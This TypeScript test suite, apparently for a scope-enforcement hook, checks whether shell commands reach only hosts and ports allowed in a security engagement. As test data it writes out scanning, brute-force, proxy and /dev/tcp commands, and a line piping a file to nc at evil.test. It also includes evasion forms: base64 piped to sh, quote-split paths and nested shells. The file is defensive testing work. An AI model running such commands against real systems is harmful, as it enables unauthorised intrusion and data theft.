  for (const line of ["curl http://open.client.test:1/", "curl open.client.test", "nmap -p- open.client.test", "nmap open.client.test 198.51.100.7", "nc 198.51.100.7 1-65535", "ping open.client.test", "ssh -p 2222 open.client.test", "echo hi > /dev/tcp/198.51.100.7/9"]) inPorts(line);
  // A host outside the list is marked for the host, whatever port the call names.
  outPorts("curl http://evil.test:8093/", R.host);
  outPorts("nmap -Pn -p 443 192.0.2.10", R.address);
  // A call that names several hosts: each with its own ports.
  inPorts("curl http://app.client.test:8093/ https://10.20.0.5/ http://open.client.test:7/");
  outPorts("curl http://app.client.test:8093/ https://10.20.0.5:9000/", R.port);
  // An address inside two entries has the ports of both: 10.20.0.5 is in the /16 too.
  inPorts("curl http://10.20.0.5:8050/");
  outPorts("curl http://10.20.0.6:443/", R.port);
});

test("TWO ENTRIES FOR ONE HOST add up; an entry with ports never widens into every port; a range of addresses takes the ports of the entries it lies inside", () => {
  const two = readScope(["app.client.test:443", "app.client.test:8443", "10.20.0.0/24:80", "10.20.0.5:22", "10.20.0.0/16:8000-8010", "10.20.0.0/16:8011-8020"]);
  const yes = (line: string) => assert.equal(outsideScope(line, two), null, line);
  const no = (line: string, why: string) => assert.equal(outsideScope(line, two), why, line);
  yes("curl https://app.client.test/ https://app.client.test:8443/");
  yes("nmap -Pn -p 443,8443 app.client.test");
  no("nmap -Pn -p 443,8443,8444 app.client.test", R.port);
  no("nmap -Pn -p 443-8443 app.client.test", R.port); // the ports between the two are not in scope
  no("nmap -Pn -p- app.client.test", R.port);
  no("curl http://app.client.test/", R.port);
  // An address inside three entries: the ports of all three.
  yes("nmap -Pn -p 22,80,8000-8020 10.20.0.5");
  no("nmap -Pn -p 22,80,8000-8021 10.20.0.5", R.port);
  // Its neighbour is inside two of them.
  yes("nmap -Pn -p 80,8005 10.20.0.6");
  no("nmap -Pn -p 22 10.20.0.6", R.port);
  // Two entries whose ports touch hold the stretch across both.
  yes("nmap -Pn -p 8000-8020 10.20.9.9");
  yes("nmap -Pn -p 8005-8015 10.20.0.0/16");
  no("nmap -Pn -p 8000-8021 10.20.9.9", R.port);
  // A range of addresses: the ports of the entries the WHOLE range lies inside. Port 80 is for the /24 only.
  yes("nmap -Pn -p 80 10.20.0.0/24");
  yes("nmap -Pn -p 80 10.20.0.1-20");
  no("nmap -Pn -p 80 10.20.0.0/23", R.port);
  no("nmap -Pn -p 22 10.20.0.4-6", R.port); // 22 is for one address of the three
  yes("nmap -Pn -p 22 10.20.0.5");
  no("nmap -Pn -p 80 10.21.0.0/24", R.range);
});

test("THE PORT A CALL NAMES: a URL's port and the port of its scheme, a URL with a user part, host:port, a program's port option before the host and after it, the words of nc and telnet, a program's own port, /dev/tcp, curl's --resolve and --connect-to", () => {
  // The default ports of http and https, and of ws, wss, ssh and sftp.
  inPorts("curl http://a.web.client.test/x");
  inPorts("curl https://a.web.client.test/x");
  inPorts("wget -q https://a.web.client.test/x");
  inPorts("curl HTTPS://10.20.0.5/");
  outPorts("curl http://10.20.0.5/", R.port); // 80 is not among 443 and 8443
  outPorts("curl https://app.client.test/", R.port); // 443 is not 8093
  inPorts("git clone ssh://git@ssh.client.test/repo.git");
  inPorts("websocat wss://10.20.0.5/feed");
  outPorts("websocat ws://10.20.0.5/feed", R.port);
  // A port written beside the host counts before the scheme's.
  inPorts("curl https://app.client.test:8093/");
  inPorts("curl http://10.20.0.5:443/");
  outPorts("curl https://a.web.client.test:8443/", R.port);
  // A URL with a user part: the port is the one after the host, never a number in front of the @.
  inPorts("curl https://user:pw@app.client.test:8093/");
  inPorts("curl https://user@app.client.test:8093/");
  outPorts("curl https://user:8093@app.client.test/", R.port);
  outPorts("curl https://app.client.test:8093@10.20.0.5:22/", R.port);
  outPorts("curl http://app.client.test:8093@evil.test:8093/", R.host);
  // host:port with no scheme, for the programs that read it so, and an option's value.
  inPorts("curl app.client.test:8093/x");
  inPorts("wget app.client.test:8093");
  inPorts("openssl s_client -connect 10.20.0.5:443");
  outPorts("openssl s_client -connect 10.20.0.5:8444", R.port);
  inPorts("mytool --target=10.20.0.5:8443");
  inPorts("mytool 10.20.0.5:8443 [2001:db8::5]:443");
  outPorts("mytool 10.20.0.5:22", R.port);
  // A program's port option, before the host and after it, joined to its letter or apart.
  for (const line of [
    "nmap -Pn -p 8093 app.client.test", "nmap -Pn app.client.test -p 8093", "nmap -Pn -p8093 app.client.test", "nmap -Pn -sV -p T:8093 app.client.test", "nmap -Pn -p 8000-8100 10.20.3.0/24", "sudo nmap -Pn -p 443,8443 10.20.0.5",
    "masscan -p8000-8100 10.20.0.0/16 --rate 100", "masscan 10.20.0.0/16 --ports 8000,8100", "masscan --ports=8050 --range 10.20.3.0/24",
    "ssh -p 22 admin@ssh.client.test", "ssh admin@ssh.client.test -p 22 uptime", "ssh -p 443 10.20.0.5", "ssh -vp443 10.20.0.5", "ssh 10.20.0.5 -p 8443", "ssh -o Port=443 10.20.0.5", "ssh -oPort=8443 10.20.0.5",
    "scp -P 443 notes.txt admin@10.20.0.5:/tmp/", "scp notes.txt -P 443 admin@10.20.0.5:/tmp/", "sftp -P 8443 admin@10.20.0.5", "sftp -oPort=443 admin@10.20.0.5:/srv",
    "dig -p 53 @dns.client.test app.client.test", "dig @dns.client.test -p 53 app.client.test mx", "host -p 53 app.client.test dns.client.test",
    "nikto -h 10.20.0.5 -p 443", "nikto -p 443,8443 -h 10.20.0.5", "hydra -l admin -P pw.txt -s 22 ssh.client.test ssh", "hydra -l admin -P pw.txt ssh.client.test ssh -s 22", "httpx -u 10.20.0.5 -p 443,8443",
  ]) inPorts(line);
  for (const line of [
    "nmap -Pn -p 8094 app.client.test", "nmap -Pn app.client.test -p 22", "nmap -Pn -p8093,22 app.client.test", "nmap -Pn -p 8093 -p 22 app.client.test", "nmap -Pn -p 7999-8100 10.20.3.0/24", "nmap -Pn -p -8093 app.client.test", "nmap -Pn -p 8093- app.client.test",
    "masscan -p1-65535 10.20.0.0/16", "masscan 10.20.0.0/16 --ports 22",
    "ssh -p 2222 admin@ssh.client.test", "ssh admin@ssh.client.test -p 2222 uptime", "ssh -p 22 10.20.0.5", "ssh -o Port=22 10.20.0.5", "ssh -p 443 -o Port=22 10.20.0.5",
    "scp -P 22 notes.txt admin@10.20.0.5:/tmp/", "sftp -P 22 admin@10.20.0.5",
    "dig -p 5353 @dns.client.test app.client.test", "host -p 5353 app.client.test dns.client.test",
    "nikto -h 10.20.0.5 -p 80", "hydra -l admin -P pw.txt -s 2222 ssh.client.test ssh", "httpx -u 10.20.0.5 -p 80",
  ]) outPorts(line, R.port);
  // The words of nc, netcat, ncat and telnet that are numbers.
  inPorts("nc 10.20.0.5 443");
  inPorts("nc -zv 10.20.3.4 8000-8100");
  inPorts("netcat -zv 10.20.0.5 443 8443");
  inPorts("ncat --ssl 10.20.0.5 8443");
  inPorts("telnet 10.20.0.5 443");
  outPorts("nc 10.20.0.5 80", R.port);
  outPorts("nc -zv 10.20.0.5 440-445", R.port);
  outPorts("nc -p 443 10.20.0.5 22", R.port); // -p is the port it sends FROM
  outPorts("netcat -zv 10.20.0.5 443 22", R.port);
  outPorts("telnet 10.20.0.5 23", R.port);
  // The program's own port when the command names none.
  inPorts("ssh admin@ssh.client.test");
  inPorts("scp notes.txt admin@ssh.client.test:/tmp/");
  inPorts("sftp admin@ssh.client.test");
  inPorts("sftp admin@ssh.client.test:/srv/files");
  inPorts("dig @dns.client.test app.client.test");
  inPorts("host app.client.test dns.client.test");
  outPorts("ssh 10.20.0.5", R.port); // 22 is not among 443 and 8443
  outPorts("telnet 10.20.0.5", R.port);
  outPorts("dig @10.20.0.5 app.client.test", R.port);
  // bash's own connections.
  inPorts("echo hi > /dev/tcp/10.20.0.5/443");
  inPorts("exec 3<>/dev/tcp/app.client.test/8093");
  outPorts("echo hi > /dev/tcp/10.20.0.5/22", R.port);
  outPorts("cat < /dev/udp/app.client.test/53", R.port);
  // curl sent somewhere else: the address and the port the connection really goes to.
  inPorts("curl --resolve open.client.test:443:10.20.0.5 https://open.client.test/");
  outPorts("curl --resolve open.client.test:22:10.20.0.5 https://open.client.test/", R.port);
  inPorts("curl --connect-to open.client.test:443:10.20.0.5:8443 https://open.client.test/");
  outPorts("curl --connect-to open.client.test:443:10.20.0.5:22 https://open.client.test/", R.port);
  outPorts("curl --connect-to open.client.test:443:10.20.0.5: https://open.client.test/", R.portUnread); // it keeps the request's port, which is not read here
  // A name a DNS program asks about is not reached: no port is asked of it. The server it asks is.
  inPorts("dig app.client.test");
  inPorts("dig +short app.client.test mx");
  inPorts("host -t mx app.client.test");
  inPorts("nslookup app.client.test");
  inPorts("whois 10.20.0.5");
  outPorts("dig evil.test", R.host);
  outPorts("nslookup app.client.test 10.20.0.5", R.portUnread);
  outPorts("whois -h app.client.test 10.20.0.5", R.portUnread);
});

test("A PORT THAT CANNOT BE READ on a host limited to ports is marked with its own reason, never let through; a scanner told to try every port or its own is marked", () => {
  // No port in the text, and no scheme to give one.
  for (const line of [
    "curl app.client.test", "curl app.client.test/login", "wget 10.20.0.5", "httpx app.client.test",
    "ping -c 1 app.client.test", "ping6 2001:db8::5", "traceroute app.client.test", "ncat app.client.test", "nc app.client.test",
    "rsync -av src/ admin@app.client.test:dst/", "hydra -l admin -P pw.txt ssh.client.test ssh", "nikto -h app.client.test", "openssl s_client -connect app.client.test",
    "mytool --target=10.20.0.5", "python3 exploit.py 10.20.0.5 443", "mytool admin@10.20.0.5", "git clone git@ssh.client.test:team/repo.git",
  ]) outPorts(line, R.portUnread);
  // A port written in a way this rule does not read: a leading zero, a service's name, a variable, a pattern, a number too big.
  for (const line of [
    "curl http://app.client.test:08093/", "curl http://app.client.test:http/", "curl http://app.client.test:99999/", "curl http://app.client.test:0/", "curl 'http://app.client.test:[8093-8095]/'", "curl 'http://app.client.test:809{3,4}/'",
    "nmap -Pn -p http app.client.test", "nmap -Pn -p '8093, 22' app.client.test", "nmap -Pn -p 'http*' app.client.test", "ssh -p ssh 10.20.0.5", "ssh -o Port=0443 10.20.0.5", "nc 10.20.0.5 0", "masscan -p0-65535 10.20.0.0/16",
    "echo hi > /dev/tcp/10.20.0.5/https", `echo hi > /dev/tcp/10.20.0.5/${D}P`, "ffuf -u http://app.client.test:FUZZ/ -w ports.txt",
  ]) outPorts(line, R.portUnread);
  outPorts(`curl http://app.client.test:${D}PORT/`, R.variable);
  // A word `host:port` given to a listed program that does not read it as a port: what follows the colon is a path
  // to sftp, and nothing to the others. It is not read as the port, so the allowed port does not let it through.
  outPorts("sftp admin@10.20.0.5:443", R.port); // sftp connects on 22 and reads 443 as a path
  outPorts("scp notes.txt admin@10.20.0.5:443", R.port);
  outPorts("nmap -Pn app.client.test:8093", R.portsAll);
  outPorts("ping app.client.test:8093", R.portUnread);
  outPorts("telnet app.client.test:8093", R.portUnread);
  // git reads `host:x` as a path on that host, reached over ssh.
  outPorts("git clone app.client.test:8093", R.portUnread);
  outPorts("git push ssh.client.test:22 main", R.portUnread);
  // A proxy, a jump host or a name server: only a port written beside it counts. Each program has its own default.
  inPorts("curl -x 10.20.0.5:8443 http://open.client.test/");
  inPorts("ssh -J admin@ssh.client.test:22 open.client.test");
  inPorts("https_proxy=http://10.20.0.5:8443 curl https://open.client.test/");
  outPorts("curl -x http://10.20.0.5 http://open.client.test/", R.portUnread); // not the scheme's 80: curl's proxy port is 1080
  outPorts("curl -x 10.20.0.5:3128 http://open.client.test/", R.port);
  outPorts("ssh -J admin@ssh.client.test open.client.test", R.portUnread);
  outPorts("https_proxy=http://10.20.0.5 curl https://open.client.test/", R.portUnread);
  outPorts("nmap -Pn -p 8093 --dns-servers 10.20.0.5 app.client.test", R.portUnread);
  // ftp opens a second connection for the data, on a port the server picks.
  outPorts("curl ftp://app.client.test:8093/file", R.portsAll);
  outPorts("wget ftp://10.20.0.5/file", R.portsAll);
  outPorts("ftp app.client.test", R.portsAll);
  outPorts("ftp app.client.test 8093", R.portsAll);
  // A SCANNER told to try every port or its own choice of ports.
  for (const line of [
    "nmap app.client.test", "nmap -Pn app.client.test", "nmap -Pn -sV app.client.test", "nmap -Pn -F app.client.test", "nmap -Pn --top-ports 100 app.client.test", "nmap -Pn --top-ports=10 -p 8093 app.client.test",
    "nmap -p 8093 app.client.test", // without -Pn it first probes ports 80 and 443, among others, to see whether the host is up
    "nmap -sn app.client.test", "nmap -PS -p 8093 app.client.test", "nmap -Pn -PS -p 8093 app.client.test", "nmap -Pn -A -p 8093 app.client.test", "nmap -Pn -O -p 8093 app.client.test", "nmap -Pn -sO -p 6 app.client.test",
    "masscan 10.20.0.0/16", "masscan --top-ports 100 -p 8050 10.20.0.0/16", "nuclei -u https://app.client.test:8093", "sudo nmap -sS 10.20.3.4", "timeout 60 nmap 10.20.3.0/24",
  ]) outPorts(line, R.portsAll);
  // The ports nmap probes to see whether a host is up are ports it reaches.
  inPorts("nmap -Pn -PS443 -p 8443 10.20.0.5");
  outPorts("nmap -Pn -PS22 -p 443 10.20.0.5", R.port);
  outPorts("nmap -PS443 -p 443 10.20.0.5", R.portsAll); // without -Pn its other probes still go out
  // `-p-` and a range open at one end are ports this rule reads: every port, which the entry does not hold.
  outPorts("nmap -Pn -p- app.client.test", R.port);
  outPorts("nmap -Pn -p 1- app.client.test", R.port);
  // ssh: the words after the host are a command for it. An option there is the command's, not ssh's.
  outPorts("ssh 10.20.0.5 mytool -p 443", R.port); // ssh connects on 22
  outPorts("ssh -p 22 10.20.0.5 mytool -p 443", R.port);
  inPorts("ssh -p 443 10.20.0.5 mytool -p 22");
  inPorts("ssh 10.20.0.5 -p 443 mytool");
  // A URL a tool is given.
  for (const [url, why] of [["https://10.20.0.5/x", null], ["http://app.client.test:8093/", null], ["app.client.test:8093/x", null], ["https://a.web.client.test/", null], ["https://[2001:db8::5]/", null], ["http://open.client.test:9/", null],
    ["http://a.web.client.test/", null], // 80 and 443 are both in scope
    ["http://10.20.0.5/", R.port], // a tool may take http to https before it asks, so both 80 and 443 are held to the list; 80 is not on it
    ["https://app.client.test/", R.port], ["https://10.20.0.5:8444/", R.port], ["app.client.test/x", R.portUnread], ["https://app.client.test:08093/", R.portUnread], ["ftp://app.client.test:8093/", R.portsAll], ["https://evil.test:8093/", R.host]] as const)
    assert.equal(outsideScopeUrl(url, narrow), why, url);
  // An option's value joined to its letter is that option's value, whatever it begins with. A port option given
  // something that is not a port leaves the port unread; a proxy or a jump host is held to the port written beside
  // it; a file of targets or settings is marked as one. An option whose value is passed over changes nothing.
  for (const line of ["ssh -p-1 ssh.client.test", "ssh -p./x ssh.client.test", "ssh -p[22] ssh.client.test", "scp -P./x f ssh.client.test:/tmp", "sftp -P/x ssh.client.test"]) outPorts(line, R.portUnread);
  for (const line of ["curl -x[2001:db8::5]:9999 https://app.client.test:8093/", "ssh -J[2001:db8::5]:9 ssh.client.test", "nc -x[2001:db8::5]:1 app.client.test 8093"]) outPorts(line, R.port);
  inPorts("curl -x[2001:db8::5]:443 https://app.client.test:8093/");
  for (const line of ["ssh -F./cfg ssh.client.test", "ssh -F/tmp/cfg ssh.client.test", "curl -K./cfg https://app.client.test:8093/", "wget -i./urls http://app.client.test:8093/", "hydra -R./x ssh.client.test ssh"]) outPorts(line, R.fromFile);
  for (const line of ["ssh -p22 ssh.client.test", "ssh -vp22 ssh.client.test", "curl -s -o./out https://app.client.test:8093/", "curl -o- https://app.client.test:8093/", "wget -O- http://app.client.test:8093/"]) inPorts(line);
  outPorts("ssh -p2222 ssh.client.test", R.port);
  // With a host that is not limited to ports: a port is not asked for, and a file of targets is marked all the same.
  inPorts("ssh -p./x open.client.test");
  for (const line of ["ssh -F./cfg open.client.test", "curl -K./cfg https://open.client.test/"]) outPorts(line, R.fromFile);
  const onlyHttp = readScope(["web.client.test:80"]);
  assert.equal(outsideScopeUrl("http://web.client.test/", onlyHttp), R.port, "an http URL with no port is held to 80 and to 443");
  assert.equal(outsideScopeUrl("http://web.client.test:80/", onlyHttp), null);
  assert.equal(outsideScope("curl http://web.client.test/", onlyHttp), null, "curl asks what it is given");
});

test("A LIST WITH NO PORT IN IT gives the same answers as before ports were read: no call is marked for a port, whatever port it names or leaves out", () => {
  const portReasons: string[] = [R.port, R.portUnread, R.portsAll];
  const lines = [
    ...Object.values(USES).flatMap(([inside, outside]) => [inside, outside]),
    "nmap app.client.test", "nmap -p- app.client.test", "nmap -A -T4 10.20.3.0/24", "masscan 10.20.0.0/16", "curl app.client.test", "curl http://app.client.test:1/", "ping app.client.test", "ftp app.client.test", "nuclei -u https://app.client.test",
    "ssh -p 2222 app.client.test", "nc app.client.test 1-65535", "rsync -av src/ app.client.test:dst/", "python3 exploit.py 10.20.3.4 4444", "echo hi > /dev/tcp/10.20.0.9/1", "curl -x http://10.20.0.1 https://app.client.test/", "git clone app.client.test:repo",
  ];
  for (const line of lines) assert.equal(portReasons.includes(outsideScope(line, scope) ?? ""), false, line);
  for (const line of lines.slice(Object.keys(USES).length * 2)) passes(line);
  for (const url of ["https://app.client.test/", "http://app.client.test:1/", "app.client.test/x", "ftp://app.client.test/file"]) assert.equal(outsideScopeUrl(url, scope), null, url);
});

test("AN OPTION THAT TAKES NO VALUE does not swallow the target after it, and an option that takes one does not turn its value into a target", () => {
  // Flags in front of a target outside the scope: each line is marked.
  const FLAGS = [
    "nmap -v 192.0.2.10", "nmap -d 192.0.2.10", "nmap -Pn -n -sS -A 192.0.2.10", "nmap -6 2001:db8:21::1", "nmap --open --reason 192.0.2.10", "nmap -sV --version-all 192.0.2.10",
    "masscan --banners 192.0.2.10 -p80", "ping -4 -n -q 192.0.2.10", "traceroute -n -I 192.0.2.10", "nc -z -v -n 192.0.2.10 80", "nc -c 192.0.2.10 443", "ncat -v --ssl 192.0.2.10 443",
    "telnet -4 192.0.2.10", "ftp -p 192.0.2.10", "curl -k -L -s -S -f -v -I 192.0.2.10", "curl -O http://192.0.2.10/a", "wget -q -c -N -r -k http://192.0.2.10/",
    "ssh -v -4 -A -N -T 192.0.2.10", "scp -p -r -q -O -B dir admin@192.0.2.10:/tmp/", "sftp -4 -C -q 192.0.2.10", "rsync -a -v -z -P src/ 192.0.2.10:dst/", "dig -4 -u @192.0.2.10 app.client.test",
    "host -a -v 192.0.2.10", "whois -H 192.0.2.10", "hydra -V -f -I -y -l admin -p x 192.0.2.10 ssh", "sqlmap --batch --random-agent -u http://192.0.2.10/", "gobuster dir -k -e -n -q -u http://192.0.2.10/",
    "nikto -ssl -nointeractive -h 192.0.2.10", "nuclei -silent -nc -u 192.0.2.10", "ffuf -c -v -u http://192.0.2.10/FUZZ", "wpscan --force --stealthy --url http://192.0.2.10/", "openssl s_client -quiet -connect 192.0.2.10:443",
    "ping6 -n -q 2001:db8:21::1", "netcat -z -v -n 192.0.2.10 80", "nslookup -debug 192.0.2.10", "httpx --follow-redirects --http2 http://192.0.2.10/",
  ];
  assert.deepEqual([...new Set(FLAGS.map((line) => line.split(" ")[0]))].sort(), Object.keys(TOOLS).sort(), "a line for every program on the list");
  for (const line of FLAGS) assert.notEqual(outsideScope(line, scope), null, `marked: ${line}`);
  // Joined one-letter options: the letter that takes a value takes the rest of the word, or the next word.
  marked("curl -sSLo out.html https://evil.test/", R.host);
  marked("curl -kx http://proxy.evil.test:3128 https://app.client.test/", R.host);
  marked("ssh -vp2222 evil.test", R.host);
  marked("nc -vzw2 192.0.2.10 80", R.address);
  marked("rsync -avze 'ssh -J jump.evil.test' src/ app.client.test:dst/", R.host);
  // A value that is not a host is not read as one, though it has the shape of a name or an address.
  passes("nmap -oN scan.nmap -oX scan.xml --script http-title.nse --exclude 192.0.2.10 app.client.test");
  passes("curl -o index.html -H 'X-Forwarded-For: 203.0.113.9' -A agent.name -e https://ref.test/ -u user:pw https://app.client.test/");
  passes("ssh -i id_ed25519.pub -l admin -L 8080:intranet.test:80 app.client.test");
  passes("wget -O page.html -U agent.name --header 'X-A: 203.0.113.9' https://app.client.test/");
  passes("hydra -l admin.name -P rockyou.txt -o found.txt app.client.test ssh");
  passes("dig -t mx -p 5353 app.client.test");
  // An option that names a host the connection goes through, or goes to instead.
  marked("curl -x http://proxy.evil.test:8080 https://app.client.test/", R.host);
  marked("curl --proxy 203.0.113.9:3128 https://app.client.test/", R.address);
  marked("curl --socks5-hostname evil.test:1080 https://app.client.test/", R.host);
  marked("curl --resolve app.client.test:443:203.0.113.9 https://app.client.test/", R.address);
  passes("curl --resolve app.client.test:443:10.20.0.9 https://app.client.test/");
  marked("curl --connect-to app.client.test:443:evil.test:443 https://app.client.test/", R.host);
  passes("curl --connect-to app.client.test:443:b.client.test:8443 https://app.client.test/");
  marked("curl --connect-to nonsense https://app.client.test/", R.unreadable);
  marked("curl --doh-url https://dns.evil.test/q https://app.client.test/", R.host);
  marked("ssh -J jump.evil.test admin@app.client.test", R.host);
  marked("ssh -J a.client.test,admin@jump.evil.test:22 app.client.test", R.host);
  passes("ssh -J a.client.test app.client.test");
  marked("ssh -o ProxyJump=jump.evil.test app.client.test", R.host);
  marked("ssh -o HostName=evil.test app.client.test", R.host);
  marked("ssh -oHostName=evil.test app.client.test", R.host);
  marked("ssh -o 'ProxyCommand nc %h %p' app.client.test", R.unreadable);
  passes("ssh -o StrictHostKeyChecking=no -o ProxyJump=none app.client.test");
  marked("ssh -W evil.test:22 app.client.test", R.host);
  marked("nmap -sI zombie.evil.test app.client.test", R.host);
  marked("nmap --proxies http://203.0.113.9:8080,socks4://10.20.0.1:1080 app.client.test", R.address);
  marked("nmap --dns-servers 203.0.113.53 app.client.test", R.address);
  marked("dig @203.0.113.53 app.client.test", R.address);
  marked("host app.client.test 203.0.113.53", R.address);
  marked("whois -h whois.evil.test 198.51.100.7", R.host);
  marked("wget -e https_proxy=proxy.evil.test:3128 https://app.client.test/", R.host);
  marked("sqlmap -u http://app.client.test/?id=1 --proxy http://203.0.113.9:8080", R.address);
  marked("nuclei -u app.client.test -proxy http://203.0.113.9:8080", R.address);
  marked("nuclei -u app.client.test,evil.test", R.host);
  marked("ffuf -u https://app.client.test/FUZZ -x http://203.0.113.9:8080", R.address);
  marked("gobuster dns --domain evil.test -w words.txt", R.host);
  marked("nikto -h app.client.test -vhost other.evil.test", R.host);
  // A host joined to its option, and a URL inside an option the list does not know.
  marked("nmap -bftp.evil.test app.client.test", R.host);
  marked("nmap -sIzombie.evil.test app.client.test", R.host);
  marked("gobuster dir -uhttps://evil.test -w words.txt", R.host);
  marked("dig -x192.0.2.10", R.address);
  marked("sqlmap -uhttp://evil.test/?id=1 --batch", R.host);
  marked("nuclei -u app.client.test -newoptionhttps://evil.test/x", R.host);
  marked("masscan -cscan.conf", R.fromFile);
  marked("dig -fnames.txt", R.fromFile);
  // A host option's value that begins with a dash is not skipped: it is not a host this rule can read.
  marked("curl -x -o https://app.client.test/", R.unreadable);
  // An option of a listed program that the list does not know: the word after it is read as a target.
  marked("nmap --some-new-option evil.test app.client.test", R.host);
  marked("nmap --some-new-option words.txt app.client.test", R.host); // a false mark, on the safe side
  marked("curl --some-new-option=https://evil.test/ https://app.client.test/", R.host);
});

test("A COMMAND INSIDE ANOTHER is read too: sudo, env, timeout, bash -c, a substitution, a pipe, ssh's remote command, a program that starts a listed one, /dev/tcp, a proxy set in a variable, another language's code, a script file", () => {
  marked("sudo nmap -sS 192.0.2.10", R.address);
  marked("timeout 5 curl http://192.0.2.10/", R.address);
  marked("nohup nmap 192.0.2.10 &", R.address);
  marked("env -i PATH=/usr/bin curl http://192.0.2.10/", R.address);
  marked(`bash -c "curl http://192.0.2.10/"`, R.address);
  marked(`sh -c 'nmap evil.test'`, R.host);
  marked(`echo ${D}(curl -s https://evil.test/x)`, R.host);
  marked("ls; nmap evil.test", R.host);
  marked("ls && nmap evil.test || true", R.host);
  marked("cat notes.txt | nc evil.test 4444", R.host);
  marked("for h in a b; do nmap evil.test; done", R.host);
  marked("ssh admin@app.client.test 'nmap 192.0.2.10'", R.address);
  passes("ssh admin@app.client.test 'nmap 10.20.0.9'");
  marked("proxychains nmap 192.0.2.10", R.address);
  marked("docker run --rm tools/img nmap evil.test", R.host);
  marked("strace -f curl https://evil.test/", R.host);
  passes("proxychains nmap 10.20.0.9");
  // Looking a program up or installing it is not starting it.
  passes("which nmap curl");
  passes("man nmap");
  passes("apt install nmap masscan");
  // bash opens a connection for this file name.
  marked("echo hi > /dev/tcp/192.0.2.10/80", R.address);
  marked("exec 3<>/dev/tcp/evil.test/443", R.host);
  marked(`bash -c 'cat < /dev/udp/203.0.113.9/53'`, R.address);
  passes("echo hi > /dev/tcp/10.20.0.9/80");
  marked(`echo hi > /dev/tcp/${D}H/80`, R.variable);
  // bash takes quotes and backslashes out of a file's name before it opens it, and a variable may hold a part of it.
  marked(`echo hi > /dev/tcp/"203.0.113.9"/80`, R.address);
  marked(`cat < /dev/tc""p/evil.test/80`, R.host);
  marked(`cat < /dev/t\\cp/evil.test/80`, R.host);
  marked(`cat < '/dev/tcp'/evil.test/80`, R.host);
  marked("cat < /dev/tcp/evil.test", R.host); // no port: it opens nothing, and it is still a host outside
  marked(`x=/dev/tcp/evil.test; cat < ${D}x/80`, R.host);
  marked(`p=tcp; cat < /dev/${D}p/evil.test/80`, R.variable);
  marked(`cat < /dev/${D}{p}`, R.variable);
  passes(`echo hi > /dev/tcp/"10.20.0.9"/80`);
  // A /dev/ path with a variable in it is refused whatever it is, a disk too. Other /dev/ files are not.
  marked(`ls /dev/${D}DISK`, R.variable);
  for (const line of ["cat < /dev/null", `echo ${D}x > /dev/null`, "head -c 4 /dev/urandom", `dd if=/dev/zero of=${D}f count=1`, "ls /dev/sd*"]) passes(line);
  // A proxy set in front of the command, or handed to it by env.
  marked("https_proxy=http://proxy.evil.test:3128 curl https://app.client.test/", R.host);
  marked("ALL_PROXY=socks5://203.0.113.9:1080 curl https://app.client.test/", R.address);
  marked("env http_proxy=http://proxy.evil.test:3128 wget https://app.client.test/", R.host);
  passes("https_proxy=http://10.20.0.1:3128 curl https://app.client.test/");
  // Any other program: a URL or an address in its words is read; a bare name is not (see the next test).
  marked("git clone https://evil.test/x.git", R.host);
  marked("mytool --target=203.0.113.9", R.address);
  marked("python3 exploit.py 192.0.2.4 4444", R.address);
  passes("python3 exploit.py 10.20.3.4 4444");
  marked(`python3 -c "import socket; socket.create_connection(('203.0.113.9', 80))"`, R.address);
  marked(`node -e "fetch('https://evil.test/x')"`, R.host);
  marked("msfconsole -q -x 'use exploit/x; set RHOSTS 192.0.2.10; run'", R.address);
  // A script file the command starts is read when the caller can give its text (the hook reads it from the disk).
  const file = (path: string) => (path.replace(/^\.\//, "") === "scan.sh" ? "#!/bin/sh\nnmap -sV 192.0.2.10\n" : path === "ok.sh" ? "nmap -sV 10.20.0.9\n" : null);
  assert.equal(outsideScope("bash scan.sh", scope, { file }), R.address);
  assert.equal(outsideScope("./scan.sh", scope, { file }), R.address);
  assert.equal(outsideScope("bash ok.sh", scope, { file }), null);
  assert.equal(outsideScope("cd tools && bash scan.sh", scope, { file: (p) => (p === "tools/scan.sh" ? "nmap 192.0.2.10" : null) }), R.address);
  // A shell whose commands are not in the text: fed through its input, or from a file the caller cannot give.
  assert.equal(outsideScope("bash scan.sh", scope), R.input, "without the file's text the script is not read, so the call is marked");
  assert.equal(outsideScope("bash missing.sh", scope, { file }), R.input);
  marked(`echo "nmap evil.test" | bash`, R.input);
  marked(`printf 'nmap evil.test\n' | sh -s`, R.input);
  marked("base64 -d <<< bm1hcCBldmlsLnRlc3Q= | sh", R.input);
  marked("bash < scan.sh", R.input);
  marked("source ./env.sh", R.input);
  marked(". ./env.sh", R.input);
  marked("ssh admin@app.client.test bash -s < local.sh", R.input);
  marked("bash -x -o pipefail scan.sh", R.input);
  marked("bash <<EOF\nnmap app.client.test\nEOF", R.input); // a here-document too, though its body is read: in doubt
  // A script the same text writes and then starts: the file on the disk is not yet the one that will run.
  const old = (path: string) => (path.replace(/^\.\//, "") === "scan.sh" ? "ls\n" : null);
  assert.equal(outsideScope("bash scan.sh", scope, { file: old }), null);
  assert.equal(outsideScope("echo 'nmap evil.test' > scan.sh; bash scan.sh", scope, { file: old }), R.input);
  assert.equal(outsideScope("echo 'nmap evil.test' > ./scan.sh && chmod +x scan.sh && ./scan.sh", scope, { file: old }), R.input);
  // `-c` puts the commands in the text, and they are read.
  passes(`bash -lc "nmap app.client.test"`);
  passes(`sh -ec 'ls; cat notes.txt'`);
});

test("WHERE THE READER STOPS READING, THE RULE REFUSES, with a reason of its own: commands nested deeper than it follows, more script files than it opens, more values of one variable than it keeps; inside those bounds a text is read as before", () => {
  const known = readScope(["app.client.test", "*.staging.client.test", "198.51.100.0/24", "2001:db8:20::/48"]);
  const is = (line: string, why: string | null, opts = {}) => assert.equal(outsideScope(line, known, opts), why, JSON.stringify(line).slice(0, 160));
  // DEPTH. A substitution in a substitution, and a shell in a shell: eight levels are read, the ninth is not.
  const sub = (n: number, c: string): string => (n ? `echo ${D}(${sub(n - 1, c)})` : c);
  const quoted = (t: string) => `'${t.replace(/'/g, `'\\''`)}'`;
  const nest = (n: number, c: string): string => (n ? `bash -c ${quoted(nest(n - 1, c))}` : c);
  for (const wrap of [sub, nest]) {
    for (const n of [1, 4, 8]) {
      is(wrap(n, "nmap evil.test"), R.host);
      is(wrap(n, "nmap app.client.test"), null);
      is(wrap(n, "ls"), null);
    }
    // Past the bound nothing is known of what was not read, so a harmless text is refused there too.
    for (const n of [9, 10, 12]) for (const inside of ["nmap evil.test", "nmap app.client.test", "ls"]) is(wrap(n, inside), R.gaveUp);
  }
  is(sub(30, "nmap evil.test"), R.gaveUp);
